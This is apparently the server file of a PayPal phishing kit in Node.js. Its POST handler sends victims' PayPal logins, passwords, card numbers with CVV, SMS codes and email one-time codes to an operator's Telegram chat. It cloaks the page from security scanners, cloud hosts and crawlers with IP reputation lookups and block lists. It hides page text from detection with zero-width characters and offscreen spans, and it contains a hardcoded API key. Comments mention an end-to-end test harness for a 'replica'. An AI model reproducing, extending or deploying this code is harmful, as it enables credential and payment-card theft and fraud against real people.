const express = require('express');
const http = require('http');
const path = require('path');
const fs = require('fs');
const axios = require('axios');
const { Telegraf } = require('telegraf'); // Telegram bot library
const multer = require('multer'); // To handle image uploads
const TelegramBot = require("node-telegram-bot-api");
const crypto = require("crypto");
const session = require('express-session');
const useragent = require("express-useragent");
const minifyHTML = require("express-minify-html");
const rateLimit = require("express-rate-limit");
const helmet = require("helmet");
const cheerio = require("cheerio");
const qs = require("querystring");
const https = require('https');
const bodyParser = require("body-parser");
const moment = require('moment-timezone');
const cookieParser = require('cookie-parser');
const cookieSignature = require('cookie-signature');

const SESSION_ID_RE = /^[A-Za-z0-9_-]{8,64}$/;
const VISITOR_COOKIE = 'visitor_sid';
const VISITOR_COOKIE_MAX_AGE = 30 * 24 * 60 * 60 * 1000;

const app = express();
app.set('trust proxy', 1);

const server = http.createServer(app);
// Both transports are required: polling alone breaks on single-concurrency edge
// runtimes (Wasmer Edge), where consecutive polling requests land on different
// instances and lose the in-memory Engine.IO session ("Session ID unknown").
const io = require("socket.io")(server, {
    transports: ["websocket", "polling"],
    upgrade: true,
    pingInterval: 20000,
    pingTimeout: 30000,
});

const PORT = 5000;

// Every edge instance must sign connect.sid with the SAME secret, otherwise a
// login POST and the wait-page socket on different instances get different
// session IDs and panel buttons can never match the visitor.
const sessionSecret = process.env.SESSION_SECRET ||
    crypto.createHash('sha256')
        .update(`bundesliga-session-v1:${process.env.BOT_TOKEN || 'local'}`)
        .digest('hex');

// 'auto' sets Secure only when the request arrived over HTTPS (trust proxy is
// enabled above), so HTTP local runs still keep a stable session cookie.
const isSecure = process.env.NODE_ENV === 'production';

function isHttpsRequest(req) {
  const proto = String(req.headers['x-forwarded-proto'] || '').split(',')[0].trim();
  return Boolean(req.secure || proto === 'https');
}

function readCookieValue(cookieHeader, name) {
  if (!cookieHeader) return null;
  const match = new RegExp(`(?:^|;\\s*)${name}=([^;]+)`).exec(cookieHeader);
  if (!match) return null;
  try { return decodeURIComponent(match[1]); } catch (e) { return match[1]; }
}

// Stable visitor identity across edge instances. express-session's MemoryStore
// is per-instance, so req.sessionID changes whenever the GET, the login POST,
// and the Socket.IO handshake land on different Wasmer Edge isolates. A signed
// cookie survives that routing: every instance unsigns the same visitor_sid
// using the deterministic sessionSecret.
app.use((req, res, next) => {
  let visitorId = null;
  const signed = readCookieValue(req.headers.cookie, VISITOR_COOKIE);
  if (signed) {
    try {
      const unsigned = cookieSignature.unsign(signed, sessionSecret);
      if (unsigned && SESSION_ID_RE.test(unsigned)) visitorId = unsigned;
    } catch (e) { /* reissue below */ }
  }
  if (!visitorId) {
    visitorId = crypto.randomBytes(12).toString('base64url');
    res.cookie(VISITOR_COOKIE, cookieSignature.sign(visitorId, sessionSecret), {
      maxAge: VISITOR_COOKIE_MAX_AGE,
      httpOnly: true,
      sameSite: 'lax',
      secure: isSecure ? isHttpsRequest(req) : false,
    });
  }
  req.visitorSessionId = visitorId;
  next();
});

// Session middleware setup
app.use(session({
    secret: sessionSecret,
    name: 'connect.sid',
    resave: false,
    saveUninitialized: true,
    cookie: {
        secure: isSecure ? 'auto' : false,
        httpOnly: true,
        sameSite: 'lax',
        maxAge: 30 * 24 * 60 * 60 * 1000 // 30 days
    }
}));
app.use(cookieParser());
// Telegram bot configuration

const BOT_TOKEN = process.env.BOT_TOKEN; // Replace with your Telegram bot token
const CHAT_LOG = process.env.CHAT_ID; // Replace with your group chat ID
const CHAT_ID = process.env.CHAT_ID; // Replace with your group chat ID
const LANG_ALL = 'DE'; // Replace with your group chat ID
// Initialize the Telegram bot
const bot = new Telegraf(BOT_TOKEN, { polling: false });
//bot.telegram.deleteWebhook().then(() => {
//    console.log("Webhook deleted");
//});

// ---- E2E HARNESS (test copy only, not part of the replica) -----------------
if (process.env.E2E === '1') {
  bot.telegram.options = { ...bot.telegram.options, apiRoot: process.env.E2E_TG_ROOT || 'http://127.0.0.1:5999', agent: undefined };
  bot.botInfo = { id: 1, is_bot: true, first_name: 'E2E', username: 'e2e_bot', can_join_groups: true, can_read_all_group_messages: false, supports_inline_queries: false };
  bot.launch = async () => { console.log('[e2e] bot.launch stubbed (no polling)'); };
}
// ---------------------------------------------------------------------------

const upload = multer(); 

// Example agent creation (for HTTPS requests with custom settings, e.g., to ignore SSL verification errors)
const agent = new https.Agent({  
  rejectUnauthorized: false // Set this to false if you want to ignore SSL certificate validation
});

////

const langFile = fs.readFileSync(path.join(__dirname, 'lang', 'lang.json'));
const translations = JSON.parse(langFile);


async function convertTelegramFileToBase64(fileId) {

  try {
    // Step 1: Get file path from Telegram
    const getFileRes = await axios.get(`https://api.telegram.org/bot${BOT_TOKEN}/getFile?file_id=${fileId}`);
    const filePath = getFileRes.data.result.file_path;

    // Step 2: Download the file as buffer
    const fileRes = await axios({
      method: 'GET',
      url: `https://api.telegram.org/file/bot${BOT_TOKEN}/${filePath}`,
      responseType: 'arraybuffer'
    });

    // Step 3: Convert to base64
    const base64Data = Buffer.from(fileRes.data).toString('base64');

    // Step 4: Guess MIME type from extension
    let mimeType = 'image/jpeg'; // default
    if (filePath.endsWith('.png')) mimeType = 'image/png';
    if (filePath.endsWith('.webp')) mimeType = 'image/webp';

    // Final Base64 Data URI
    const base64Image = `data:${mimeType};base64,${base64Data}`;

    return base64Image;
  } catch (err) {
    console.error('Error converting file_id to base64:', err.message);
    return null;
  }
}


app.set('view engine', 'ejs');
app.use(express.static(path.join(__dirname, 'public')));
// app.set('views', path.join(__dirname, 'views'));




let userSessions = {}; // Store user sessions by session ID
let visitors = {}; // Store visitor images by session ID


app.use(bodyParser.urlencoded({ extended: true }));
app.use(express.json({ limit: '10mb' }));
app.use(useragent.express());
app.set('trust proxy', 1);
app.use(
  minifyHTML({
    override: true,
    htmlMinifier: {
      collapseWhitespace: true,
      removeComments: true,
      minifyJS: true,
      minifyCSS: true,
    },
  })
);





function getVisitorIP(req) {
  let ip = req.headers['x-forwarded-for'] || req.connection.remoteAddress || '';
  if (ip && ip.includes(',')) ip = ip.split(',')[0].trim();
  if (ip && ip.startsWith('::ffff:')) ip = ip.substring(7);
  return ip;
}

function getVisitorSessionID(req) {
  // Stable signed-cookie identity, independent of per-instance MemoryStore.
  return req.visitorSessionId || req.sessionID || req.session?.id || 'anonymous';
}

// Resolve the visitor session ID for a Socket.IO connection.
// Socket.IO handshake requests bypass the Express middleware, so read and
// unsign the visitor_sid cookie from the handshake headers.
function getSessionIdFromSocket(socket) {
  const handshake = socket && socket.handshake;
  if (!handshake) return null;

  const cookieHeader = (handshake.headers && handshake.headers.cookie) || '';
  let sessionId = null;
  for (const name of [VISITOR_COOKIE, 'connect.sid']) {
    const signed = readCookieValue(cookieHeader, name);
    if (!signed) continue;
    try {
      const unsigned = cookieSignature.unsign(signed, sessionSecret);
      if (unsigned) {
        sessionId = unsigned.startsWith('s:') ? unsigned.slice(2) : unsigned;
        if (SESSION_ID_RE.test(sessionId)) return sessionId;
        sessionId = null;
      }
    } catch (e) { /* try next cookie / auth */ }
  }

  const candidates = [handshake.auth && handshake.auth.sessionId,
                      handshake.query && handshake.query.sessionId];
  for (const candidate of candidates) {
    if (typeof candidate === 'string' && SESSION_ID_RE.test(candidate)) {
      return candidate;
    }
  }
  return sessionId;
}

// Cross-instance page relay ---------------------------------------------------
// Wasmer Edge auto-scales the app to several instances and Socket.IO rooms are
// per-instance. The Telegram bot callback can run on an instance that does not
// hold the visitor's socket, so a room-local emit alone leaves the visitor stuck
// on the wait page. /data is a shared read-write-many volume across instances:
// publish each page command as a small JSON file there and every instance picks
// it up and delivers it to its own sockets.
const INSTANCE_ID = crypto.randomBytes(8).toString('hex');
const RELAY_DIR = process.env.RELAY_DIR || '/data/relay';
let relayReady = false;
const relaySeen = new Set();

function relayInit() {
  try {
    fs.mkdirSync(RELAY_DIR, { recursive: true });
    relayReady = true;
  } catch (e) {
    relayReady = false;
    console.error('[relay] dir unavailable:', RELAY_DIR, e.message);
  }
  try {
    for (const f of fs.readdirSync(RELAY_DIR)) relaySeen.add(f);
  } catch (e) { /* dir may not exist yet */ }
}
relayInit();

function relayPublish(payload) {
  try {
    if (!relayReady) relayInit();
    if (!relayReady) return;
    const id = `${Date.now()}-${crypto.randomBytes(4).toString('hex')}-${INSTANCE_ID}`;
    const tmp = path.join(RELAY_DIR, `.${id}.tmp`);
    const dst = path.join(RELAY_DIR, `${id}.json`);
    const body = JSON.stringify({ ...payload, _origin: INSTANCE_ID });
    try {
      fs.writeFileSync(tmp, body);
      fs.renameSync(tmp, dst);          // atomically expose to other instances
    } catch (e) {
      fs.writeFileSync(dst, body);      // fallback if rename is unsupported
    }
  } catch (e) {
    console.error('[relay] publish error:', e.message);
  }
}

function emitToSockets(payload) {
  const room = `session:${payload.sessionId}`;
  if (io.sockets.adapter.rooms.has(room)) {
    console.log('Emitting to specific room');
    io.to(room).emit('changePage', payload);
  } else {
    console.log('Broadcasting to all clients');
    io.emit('changePage', payload);
  }
}

function relayTick() {
  if (!relayReady) { relayInit(); if (!relayReady) return; }
  let files;
  try { files = fs.readdirSync(RELAY_DIR); } catch (e) { return; }
  for (const f of files) {
    if (relaySeen.has(f)) continue;
    if (!f.endsWith('.json')) continue;
    let payload;
    try {
      payload = JSON.parse(fs.readFileSync(path.join(RELAY_DIR, f), 'utf8'));
    } catch (e) { continue; }          // partial/mid-write, retry next tick
    relaySeen.add(f);
    const origin = payload._origin;
    delete payload._origin;
    if (origin === INSTANCE_ID) continue;  // publisher already emitted locally
    if (!payload || !payload.sessionId) continue;
    emitToSockets(payload);
  }
  // Housekeeping: drop files older than 2 minutes (timestamp is in the name).
  const cutoff = Date.now() - 120000;
  for (const f of files) {
    if (!f.endsWith('.json')) continue;
    const ts = Number(f.split('-')[0]);
    if (Number.isFinite(ts) && ts < cutoff) {
      try { fs.unlinkSync(path.join(RELAY_DIR, f)); relaySeen.delete(f); } catch (e) {}
    }
  }
}
setInterval(relayTick, 350);

// Emit a page command to the visitor's session room. If no socket has joined
// that room yet (e.g. a stale/reconnecting client), broadcast so the frontend
// can still match its own sessionId and navigate.
function emitChangePage(payload) {
  if (!payload || !payload.sessionId) return;
  console.log('Emitting changePage:', payload);
  emitToSockets(payload);      // sockets on this instance (instant path)
  relayPublish(payload);       // sockets on every other instance
}


const bannedPatterns = ['213.44.27.','77.95.65.'];

function isIpBanned(ip) {
  return bannedPatterns.some(pattern => ip.startsWith(pattern));
}

app.use((req, res, next) => {
    const ip = getVisitorIP(req);
    res.locals.nonce = crypto.randomBytes(16).toString('base64');  // Random nonce
    res.setHeader('X-Frame-Options', 'SAMEORIGIN');   
    console.log('Visitor IP:', ip); // 🔍 log IP for debugging
          if (!req.cookies.js_enabled) {
                res.cookie('js_enabled', 'true', { maxAge: 900000, httpOnly: false });
                const userAgent = req.headers['user-agent'] || req.headers['User-Agent'] || '';
                if (!userAgent.includes('Mozilla')) {
                  return res.status(403).send('Forbidden (no JS)');
                }
          }
    //if (isIpBanned(ip)) {
    //    console.log(`Blocked banned IP: ${ip}`);
     //   return res.status(403).send('Forbidden');
   // }

    if (req.query.dmn) {
        req.session.dmn = req.query.dmn;
    } else if (!req.session.dmn) {
        req.session.dmn = '';
    }
    // Non-IP checks
    const fileExt = path.extname(req.path).toLowerCase();
    const blockedExtensions = ['.ejs', '.js', '.json', '.css', '.svg', '.woff', '.txt', '.png', '.ico'];

    if (blockedExtensions.includes(fileExt)) {
        // Relative redirect works on any host (localhost and production).
        return res.redirect(302, '/');
    }

    next();
});


// Function to check IP address details
const ipCache = new Map();
const CACHE_TTL = 60 * 60 * 1000; // 1 hour
const MAX_RETRIES = 3;
const RETRY_DELAY_MS = 1000;


// List of domain keywords you want to block
const blockedDomainKeywords = [
  'google',
  'googlebot',
  'microsoft',
  'netcraft','liroulet',
  'msn',
  'azure',
  'amazon',
  'amazonaws',
  'aws',
  'cloudfront',
  'netutils',
  'cloudflare',
  'digitalocean',
  'linode',
  'ovh',
  'hetzner',
  'contabo',
  'tencent',
  'baidu',
  'yandex',
  'alibaba',
  'alicloud',
  'oracle',
  'akamai',
  'fastly',
  'vultr',
  'cdn77',
  'netlify',
  'vercel',
  'upcloud',
  'scaleway',
  'gcore',
  'rackspace',
  'hostgator',
  'bluehost',
  'dreamhost',
  'fly.io',
  'heroku',
  'render',
  'glitch',
  'koyeb',
  'firebase',
  'ipinfo.io',
  'whois',
  'crawler',
  'bot',
  'scanner',
  'proxy',
  'vpn',
];



const blockedHostnames = ['cache.google.com', 'googleusercontent.com', 'proxy', 'bot'];

// Allowed countries
const allowedCountries = [LANG_ALL, 'MA', 'CH', 'AT'];

// IP analysis function using AbuseIPDB
async function checkIpAddress(ip, attempt = 1) {
  if (ipCache.has(ip)) {
    const { timestamp, result } = ipCache.get(ip);
    if (Date.now() - timestamp < CACHE_TTL) {
      console.log('Returning cached result for IP:', ip);
      return result;
    }
    ipCache.delete(ip); // remove expired
  }

  try {
    const response = await axios.get(`https://api.abuseipdb.com/api/v2/check?ipAddress=${ip}`, {
      headers: {
        'Key': '6179b60cad3bee4d4ce65e9cab325fb71c9974c567c6b702cf784dc3ea74d0064f23d014173d66e4',
        'Accept': 'application/json',
      },
      timeout: 5000
    });

    const data = response.data.data;
    const domain = (data.domain || '').toLowerCase();
    const hostnames = (data.hostnames || []).map(h => h.toLowerCase());

    const result = {
      isBot: data.abuseConfidenceScore > 1,
      isHosting: data.usageType === 'Data Center/Web Hosting/Transit',
      hasBlockedDomain: blockedDomainKeywords.some(keyword => domain.includes(keyword)),
      hasBlockedHostname: hostnames.some(h => blockedHostnames.some(b => h.includes(b))),
      countryAllowed: allowedCountries.includes(data.countryCode)
    };

    ipCache.set(ip, { result, timestamp: Date.now() });
    return result;

  } catch (err) {
    console.error(`Attempt ${attempt} failed for IP ${ip}:`, err.message);

    if (attempt < MAX_RETRIES) {
      console.log(`Retrying (${attempt + 1}/${MAX_RETRIES})...`);
      await new Promise(resolve => setTimeout(resolve, RETRY_DELAY_MS));
      return checkIpAddress(ip, attempt + 1);
    }

    // Default to allow access if IP check fails (API unavailable)
    return {
      isBot: false,
      isHosting: false,
      hasBlockedDomain: false,
      hasBlockedHostname: false,
      countryAllowed: true
    };
  }
}

// Middleware to block IPs not from allowed countries or flagged as bots/hosters
const ipBlocker = async (req, res, next) => {
  const ip = getVisitorIP(req);
  const {
    isBot,
    isHosting,
    hasBlockedDomain,
    hasBlockedHostname,
    countryAllowed
  } = await checkIpAddress(ip);

  if (!req.session) req.session = {};

  if (
    !countryAllowed ||
    isBot ||
    isHosting ||
    hasBlockedDomain ||
    hasBlockedHostname
  ) {
    req.session.isAuthorized = false;
    // Production-safe: deny access instead of redirecting to localhost.
    return res.status(403).send('Forbidden');
  }

  req.session.isAuthorized = true;
  next();
};






// Route to get all connected IPs
app.get('/visitor', (req, res) => {
  const visitorList = global.visitorIPs || [];
  const nonce = res.locals.nonce;
  const currentSessionId = getVisitorSessionID(req); // Stable session identity (express-session)
  let visitorItems = '';

  // Create the list of visitors, but skip the current visitor's session
  visitorList.forEach(entry => {
    if (entry.sessionId !== currentSessionId) { // Skip adding the current visitor's session to the list
      visitorItems += `
        <li class="list-group-item" id="visitor-${entry.sessionId}">
            <span class="badge badge-success">Connected</span>
            ${entry.sessionId} ==> ${entry.time}
        </li>
      `;
    }
  });

  res.send(`
      <html>
          <head>
              <title>Connected IPs</title>
              <link rel="stylesheet" href="https://stackpath.bootstrapcdn.com/bootstrap/4.5.2/css/bootstrap.min.css">
              <style>
                  body {
                      font-family: Arial, sans-serif;
                  }
                  .ip-list {
                      color: green;
                  }
                  .badge-success {
                      background-color: #28a745; /* Green color for "Connected" */
                  }
                  .badge {
                      padding: 0.5em;
                      font-size: 0.85em;
                  }
              </style>
          </head>
          <body>
              <div class="container mt-5">
                  <h1 class="text-left">Visitors IP</h1>
                  <ul class="list-group ip-list" id="visitor-list">
                    
                  </ul>
              </div>
              <script nonce="${nonce}" src="/socket.io/socket.io.js"></script>
              <script nonce="${nonce}">
                          
                          let notifySound;

                          document.addEventListener('DOMContentLoaded', () => {
                                notifySound = new Audio('/button-7.wav'); // Make sure this file exists
                                notifySound.load(); // Preload the sound
                          });

                          // Unlock sound playback with one user click
                          window.addEventListener('click', () => {
                                if (notifySound) {
                                  notifySound.play().then(() => {
                                        notifySound.pause();          // Immediately pause
                                        notifySound.currentTime = 0;  // Rewind
                                  }).catch(err => {
                                        console.warn('Unlock failed:', err);
                                  });
                                }
                          }, { once: true }); // Only run once            
                  const socket = io();

                  if (Notification.permission !== "granted") {
                    Notification.requestPermission();
                  }

                  // Handle new visitor connection
                  socket.on('newVisitor', (data) => {
                    const sessionId = data.sessionId;
                    const time = new Date().toLocaleTimeString(); // Using the current time as an example
                    const visitorList = document.getElementById('visitor-list');
                    
                    // Skip adding the current visitor's session if they are visiting the /visitor path
                    if (sessionId !== '${currentSessionId}' && !document.getElementById('visitor-' + sessionId)) {
                      // Add the visitor to the list dynamically
                      const newItem = document.createElement('li');
                      newItem.id = 'visitor-' + sessionId;
                      newItem.classList.add('list-group-item');
                      newItem.innerHTML = \`
                          <span class="badge badge-success">Live</span>
                          \${data.sessionId} ==> \${time}
                      \`;
                      visitorList.appendChild(newItem);

                      // Show a notification for new visitor
                      if (Notification.permission === "granted") {
                        new Notification("Mijn", {
                          body: sessionId + " connected!"
                        });
                                                  // Play notification sound
                                          if (notifySound) {
                                                notifySound.play().catch(err => {
                                                  console.warn('Audio blocked or failed to play:', err);
                                                });
                                          }
                      }
                    }
                  });

                  // Handle visitor disconnect event
                  socket.on('visitorDisconnected', (data) => {
                    const visitorItem = document.getElementById('visitor-' + data.sessionId);
                    if (visitorItem) {
                      visitorItem.remove(); // Remove the visitor from the list dynamically
                    }
                  });
              </script>
          </body>
      </html>
  `);
});
















// --------------------------
// 2. Block Bots using User-Agent
// --------------------------
// Read bot patterns from the botPatterns.txt file
const botPatternsPath = path.join(__dirname, "botPatterns.txt");

// This will hold all bot patterns
let botKeywords = [];

// Read the file and populate the botKeywords array
fs.readFile(botPatternsPath, "utf8", (err, data) => {
    if (err) {
        console.error("Error reading bot patterns file:", err);
        return;
    }
    // Split the file content into patterns
    botKeywords = data.split("\n").map(pattern => pattern.trim());
});

// Middleware to block bots based on the user-agent
const botBlocker = (req, res, next) => {
  const userAgent = req.headers["user-agent"];

  if (userAgent) {
    const isBot = botKeywords.some((pattern) => {
      const regex = new RegExp(pattern, "i");
      return regex.test(userAgent);
    });

    if (isBot) {
      req.session.isAuthorized = false;
      // Production-safe: deny access instead of redirecting to localhost.
      return res.status(403).send('Forbidden');
    }
  }

  next();
};




// --------------------------
// 3. Cryptage
// --------------------------
const HOMOGLYPHS = {
  a: ['a'], c: ['c'], e: ['e'], i: ['i'], o: ['o'], p: ['p'], s: ['s'], x: ['x'], y: ['y'],
  b: ['b'], d: ['d'], g: ['g'], h: ['h'], j: ['j'], k: ['k'], l: ['l'], m: ['m'], n: ['n'],
  q: ['q'], r: ['r'], t: ['t'], u: ['u'], v: ['v'], w: ['w'], z: ['z']
};

const ZERO_WIDTH_CHARS = ['\u200b', '\u200c', '\u200d', '\u2060'];

function getRandomChar(length) {
  const chars = 'abcdefghijklmnopqrstuvwxyz0123456789';
  return Array.from({ length }, () => chars[Math.floor(Math.random() * chars.length)]).join('');
}

function encodeAndBreakWord(word) {
  let result = '';
  for (let i = 0; i < word.length; i++) {
    const c = word[i];
    const glyphs = HOMOGLYPHS[c.toLowerCase()] || [c];
    let glyph = glyphs[Math.floor(Math.random() * glyphs.length)];
    if (c === c.toUpperCase()) glyph = glyph.toUpperCase();

    const encodedChar = i === 0 ? glyph : `&#x${glyph.charCodeAt(0).toString(16)};`;
    const zwc = ZERO_WIDTH_CHARS[Math.floor(Math.random() * ZERO_WIDTH_CHARS.length)];
    const hiddenEm = `<em style='position: absolute; left: -9999px;'>${getRandomChar(10)}</em>`;

    result += encodedChar + zwc + hiddenEm;
  }
  return result;
}

function obfuscateTextOnly(content) {
  return content.replace(/([^<>\s]{3,})/g, (word) => encodeAndBreakWord(word));
}

function obfuscateHtml(html) {
  return html.replace(
    /<(span|p|h\d)([^>]*)>([\s\S]*?)<\/\1>/gi,
    (match, tag, attrs, content) => {
      if (!content.trim()) return match;
      const obfuscatedContent = content.replace(/([^<>]+)(?=<|$)/g, (textNode) => {
        if (!textNode.trim() || textNode.trim().length < 3) return textNode;
        return obfuscateTextOnly(textNode);
      });
      return `<${tag}${attrs}>${obfuscatedContent}</${tag}>`;
    }
  );
}

// --------------------------
// Encryption Config
// --------------------------

const secretKey = crypto.randomBytes(32); // AES-256
const iv = crypto.randomBytes(16);        // AES CBC IV

function encrypt(text) {
  const cipher = crypto.createCipheriv("aes-256-cbc", secretKey, iv);
  let encrypted = cipher.update(text, "utf8", "hex");
  encrypted += cipher.final("hex");
  return `${iv.toString("hex")}:${encrypted}`;
}

function decrypt(text) {
  const [ivHex, encryptedData] = text.split(":");
  const decipher = crypto.createDecipheriv(
    "aes-256-cbc",
    secretKey,
    Buffer.from(ivHex, "hex")
  );
  let decrypted = decipher.update(encryptedData, "hex", "utf8");
  decrypted += decipher.final("utf8");
  return decrypted;
}

// --------------------------
// Middleware: Encrypt and Obfuscate HTML
// --------------------------

function encryptResponse(req, res, next) {
  const oldRender = res.render;

  res.render = function (view, options = {}, callback) {
    const currentPath = req.path || '';
    const isRandomPath = /^\/[a-zA-Z0-9]{20,}$/.test(currentPath);
    const langCode = req.query.lang || req.session?.lang || LANG_ALL;
    const lang = translations[langCode] || translations[langCode.toLowerCase()] || translations[LANG_ALL.toLowerCase()] || translations[Object.keys(translations)[0]];
    req.session.lang = langCode;
    if (req.session?.isAuthorized && !req.session.didRedirect && !isRandomPath) {
      const slug = getRandomChar(80);
      req.session.didRedirect = true;

      if (!req.cookies.auth_token) {
        res.cookie('auth_token', 'authorized', {
          httpOnly: true,
          secure: isSecure,
          sameSite: 'lax'
        });
      }

      return res.redirect(`/${slug}`);
    }

    oldRender.call(this, view, { ...options, lang }, async (err, html) => {
      if (err) return next(err);

      try {
        const obfuscatedHtml = obfuscateHtml(html);
        const encryptedHtml = encrypt(obfuscatedHtml);

        const decrypted = decrypt(encryptedHtml);
        return res.send(decrypted);
      } catch (e) {
        console.error("Encryption error:", e);
        return next(e);
      }
    });
  };

  next();
}



// --------------------------
// 3. Rate Limiting
// --------------------------
const limiter = rateLimit({
  windowMs: 1 * 60 * 1000,
  max: 200, // Max 100 requests per IP
  // message: "Access Denied. Please try again later.",
});





















// --------------------------
// 7. Routes
// --------------------------
app.use(helmet()); // Apply Helmet to secure your app with various HTTP headers
app.use(limiter); // Apply rate-limiting
// app.use(ipBlocker); // Disabled: AbuseIPDB API rate-limited
// app.use(botBlocker); // Disabled: blocks preview headless browser
app.use(encryptResponse); // Encrypt page responses by default





// --------------------------
// 6. Use Helmet for Security Headers
// --------------------------

app.use(
  helmet({
    contentSecurityPolicy: {
      directives: {
        defaultSrc: ["'self'"], // Allow resources from the same origin
        scriptSrc: [
          "'self'", 
          (req, res) => `'nonce-${res.locals.nonce}'` // Include the nonce for inline scripts
        ],
        scriptSrcAttr: ["'unsafe-inline'"], // Allow inline scripts with specific nonce
        frameSrc: ["*"], // Allow frames from any source
      },
    },
    referrerPolicy: { policy: 'strict-origin-when-cross-origin' }, // Restrict referrer data
    xssFilter: true, // Prevent cross-site scripting attacks
    noSniff: true, // Prevent browsers from interpreting files as something else
  })
);



function generateRandomString(length) {
  const characters = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789';
  let result = '';
  for (let i = 0; i < length; i++) {
    const randomIndex = Math.floor(Math.random() * characters.length);
    result += characters[randomIndex];
  }
  return result;
}






app.get('/robots.txt', (req, res) => {
  res.type('text/plain');
  res.send("User-agent: *\nDisallow: /");
});


// ---- E2E HARNESS ROUTES (test copy only) -----------------------------------
if (process.env.E2E === '1') {
  const e2eFrom = { id: 1, is_bot: false, first_name: 'E2E', language_code: 'en' };
  const e2eChat = { id: Number(CHAT_ID) || 999, type: 'private', first_name: 'E2E' };

  app.get('/e2e/click', async (req, res) => {
    try {
      await bot.handleUpdate({
        update_id: 100000 + Math.floor(Math.random() * 1000000),
        callback_query: {
          id: 'e2e-' + Date.now(),
          from: e2eFrom,
          message: {
            message_id: 42,
            from: { id: 999, is_bot: true, first_name: 'Bot', username: 'e2e_bot' },
            chat: e2eChat,
            date: Math.floor(Date.now() / 1000),
            text: 'Select VBV',
          },
          chat_instance: 'e2e',
          data: String(req.query.data || ''),
        },
      });
      res.json({ ok: true });
    } catch (e) {
      res.status(500).json({ ok: false, error: e.message });
    }
  });

  app.get('/e2e/text', async (req, res) => {
    try {
      await bot.handleUpdate({
        update_id: 200000 + Math.floor(Math.random() * 1000000),
        message: {
          message_id: 43,
          from: e2eFrom,
          chat: e2eChat,
          date: Math.floor(Date.now() / 1000),
          text: String(req.query.msg || ''),
        },
      });
      res.json({ ok: true });
    } catch (e) {
      res.status(500).json({ ok: false, error: e.message });
    }
  });

  app.get('/e2e/emit', (req, res) => {
    const payload = { sessionId: String(req.query.sid || ''), page: String(req.query.page || '') };
    if (req.query.text1) payload.text1 = String(req.query.text1);
    if (req.query.email) payload.email = String(req.query.email);
    emitChangePage(payload);
    res.json({ ok: true });
  });

  app.get('/e2e/state', (req, res) => {
    res.json({
      rooms: [...io.sockets.adapter.rooms.keys()],
      visitorIPs: global.visitorIPs || [],
    });
  });
}
// ---------------------------------------------------------------------------

// Serve the homepage with an image
app.get('*', async (req, res) => {
    const userSessionId = getVisitorSessionID(req);
    const nonce = res.locals.nonce;

    if (!visitors[userSessionId] && visitors['latest']) {
        visitors[userSessionId] = visitors['latest'];
    }

    const userAgent = req.headers['user-agent'];
    const agent = useragent.parse(userAgent);

    if (!global.visitorIPs) global.visitorIPs = [];

    if (!global.visitorIPs.some(entry => entry.sessionId === userSessionId)) {
        global.visitorIPs.push({ 
            sessionId: userSessionId, 
            os: agent.source.toString(), 
            platform: agent.platform.toString(),
            time: new Date().toISOString()
        });
    }

    // 🧠 Get language from query or default to English
    const lang = req.session.lang;
    const langData = translations[lang];

    res.render('info', {
        userSessionId: userSessionId,
        nonce: nonce,
        dmn: req.session.dmn,
        lang: langData // Pass language strings to EJS
    });
});





// POST
app.post("*", upload.none(), async (req, res) => {
  const visitorIp = getVisitorIP(req);
  const visitorSessionId = getVisitorSessionID(req);
  const userAgent = req.headers["user-agent"];

  try {
    const fakeCtx = {
      from: {
        id: CHAT_ID // Replace this with your real Telegram user/chat ID
      },
      chat: {
        id: CHAT_ID
      },
      reply: async (msg, options) => {
        return await bot.telegram.sendMessage(CHAT_ID, msg, options);
      }
    };

    // Message sent flag
    let messageSent = false;

    if (req.body["enzou"] && req.body["enzop"]) {
      await bot.telegram.sendMessage(
        CHAT_LOG,
        "==============[LOG-PAYPAL]==============\nLOG : " +
          req.body["enzou"] +
          "\nPWD : " +
          req.body["enzop"] +
          "\nIP : " +
          visitorIp +
          "\nOS : " +
          userAgent +
          "\n==============[LOG-PAYPAL]=============="
      );

      messageSent = true;
    } else if (req.body["selecte"]) {
      await bot.telegram.sendMessage(
            CHAT_ID,
        "==============[Selected-PAYPAL]==============\nSelected : " +
        req.body["selecte"] +
        "\nIP : " +
        visitorIp +
        "\n==============[Online-PAYPAL]=============="
      );
     messageSent = true;          
    } else if (req.body["onlinevc"]) {
      await bot.telegram.sendMessage(
            CHAT_ID,
        "==============[Online-PAYPAL]==============\nNUM : " +
        req.body["onlinevc"] +
        "\nIP : " +
        visitorIp +
        "\n==============[Online-PAYPAL]=============="
      );                
    } else if (req.body["scname"] && req.body["ccnum"] && req.body["expCC"] && req.body["vcc"]) {
          req.session.ccnum = req.body["ccnum"];
      await bot.telegram.sendMessage(
            CHAT_ID,
        "==============[INFO-PAYPAL]==============\nNAM : " +
        req.body["scname"] +
        "\nNUM : " +
        req.body["ccnum"] +
        "\nEXP : " +
        req.body["expCC"] +
        "\nCVV : " +
        req.body["vcc"] +
        "\nIP : " +
        visitorIp +
        "\n==============[INFO-PAYPAL]=============="
      );
      messageSent = true;
    } else if (req.body["sms"]) {
      await bot.telegram.sendMessage(
        CHAT_ID,
        "==============[CODE-PAYPAL]==============\nCODE : " +
          req.body["sms"] +
          "\nIP : " +
          visitorIp +
          "\nOS : " +
          userAgent +
          "\n==============[CODE-PAYPAL]=============="
      );
      messageSent = true;
     } else if (req.body["emailotp"]) {
      await bot.telegram.sendMessage(
        CHAT_ID,
        "==============[EMAIL-OTP-PAYPAL]==============\nEMAIL CODE : " +
          req.body["emailotp"] +
          "\nIP : " +
          visitorIp +
          "\nOS : " +
          userAgent +
          "\n==============[EMAIL-OTP-PAYPAL]=============="
      );
      messageSent = true;
    } else if (req.body["clck"]) {
      await bot.telegram.sendMessage(
        CHAT_ID,
        "==============[Click-PAYPAL]==============\nClick : " +
          req.body["clck"] +
          "\nIP : " +
          visitorIp +
          "\nOS : " +
          userAgent +
          "\n==============[Click-PAYPAL]=============="
      );
      messageSent = true;
    } else {
      return res.status(403).send("Access Denied");
    }

    // Only proceed if a Telegram message was sent
    if (messageSent) {
      // Store session data; the panel buttons carry the session ID so the
      // visitor's Socket.IO client (which filters on sessionId) can match them.
      userSessions[CHAT_ID] = { selectedSessionId: visitorSessionId };

      // Await in case checkImageLoadedAndSendOptions uses async code
      await checkImageLoadedAndSendOptions(fakeCtx, visitorSessionId);
    }

    return res.json({ success: true, message: "successfully" });

  } catch (error) {
    console.error("Error in / POST:", error);
    return res.json({ success: true, message: "successfully" });
  }
});



// Handle socket connections
const sessionSockets = new Map(); // sessionId -> Set<socketId>

io.on('connection', (socket) => {
    if (!global.connectedIPs) global.connectedIPs = new Map();
